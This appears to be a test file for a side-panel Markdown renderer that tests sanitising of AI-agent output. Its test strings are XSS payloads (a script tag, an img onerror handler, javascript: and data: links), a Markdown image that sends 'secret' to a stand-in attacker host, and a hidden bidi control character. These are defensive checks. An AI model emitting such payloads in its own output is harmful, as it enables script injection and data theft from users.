// Markdown rendering at the UI boundary (server-rendered markup, no DOM): what the user sees for assistant
// and result text, and what a hostile model string must not become (spec §13).

import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { ActivityLog, Result } from '../../entrypoints/sidepanel/Conversation';
import { Markdown } from '../../entrypoints/sidepanel/Markdown';
import type { ActivityEntry } from '../../lib/shared/types';

const md = (text: string) => renderToStaticMarkup(createElement(Markdown, { text }));

describe('Markdown', () => {
  it('renders emphasis, inline code, and a fenced block as elements', () => {
    const html = md('**bold** and `code`\n\n```\nconst x = 1;\n```');
    expect(html).toContain('<strong>bold</strong>');
    expect(html).toContain('<code>code</code>');
    expect(html).toContain('<pre>');
    expect(html).toContain('const x = 1;');
  });

  it('renders a GFM table', () => {
    const html = md('| a | b |\n| --- | --- |\n| 1 | 2 |');
    expect(html).toContain('<table>');
    expect(html).toContain('<th>a</th>');
    expect(html).toContain('<td>1</td>');
  });

  it('never turns raw HTML into DOM', () => {
    const html = md('<script>alert(1)</script>\n\n<img src=x onerror="alert(1)">');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('<img');
    expect(html).toContain('alert(1)'); // shown as text, not run
  });

  it('drops a javascript: link target', () => {
    const html = md('[x](javascript:alert(1))');
    expect(html).not.toContain('javascript:');
    expect(html).toContain('>x</a>');
  });

  it('never fetches an image from model text, and shows its alt text instead', () => {
    const html = md('![chart](https://attacker.test/p?d=secret)');
    expect(html).not.toContain('<img');
    expect(html).not.toContain('attacker.test');
    expect(html).toContain('[chart]');
  });

  it('drops a data: link target and keeps autolinks as links, never as sources', () => {
    const html = md('[x](data:text/html,<b>)\n\n<https://evil.test/x>');
    expect(html).not.toContain('data:');
    expect(html).not.toContain('src=');
    expect(html).toContain('href="https://evil.test/x"');
  });

  it('opens links in a new tab without handing over the opener', () => {
    const html = md('[x](https://example.test/page)');
    expect(html).toContain('href="https://example.test/page"');
    expect(html).toContain('target="_blank"');
    expect(html).toContain('rel="noopener noreferrer"');
  });

  // Bidi controls are the same hazard in markdown as in plain text (spec §9.5.3): they show as markers.
  it('marks hidden characters before parsing', () => {
    const html = md('safe\u{202E}txet');
    expect(html).toContain('⟨U+202E⟩');
    expect(html).not.toContain('\u{202E}');
  });

  it('renders markdown for the agent only: user text stays literal', () => {
    const entry = (id: string, kind: 'user' | 'assistant'): ActivityEntry => ({
      id,
      sessionId: 's1',
      runId: 'r1',
      at: 1,
      kind,
      text: '**bold**',
    });
    const html = renderToStaticMarkup(
      createElement(ActivityLog, { entries: [entry('1', 'user'), entry('2', 'assistant')], datasets: [] }),
    );
    expect(html.match(/<strong>bold<\/strong>/g)).toHaveLength(1);
    expect(html).toContain('**bold**');
  });

  it('renders the result as markdown and its evidence as literal text in a collapsed section', () => {
    const html = renderToStaticMarkup(createElement(Result, { text: '**done**', evidence: '**raw**\u{202E}' }));
    expect(html).toContain('<strong>done</strong>');
    expect(html).toContain('<details class="evidence">');
    expect(html).toContain('<summary>Evidence</summary>');
    expect(html).toContain('**raw**⟨U+202E⟩');
    expect(html).not.toContain('<strong>raw</strong>');
  });

  it('renders a result with no evidence and no empty disclosure', () => {
    const html = renderToStaticMarkup(createElement(Result, { text: 'done' }));
    expect(html).toContain('done');
    expect(html).not.toContain('<details');
  });
});
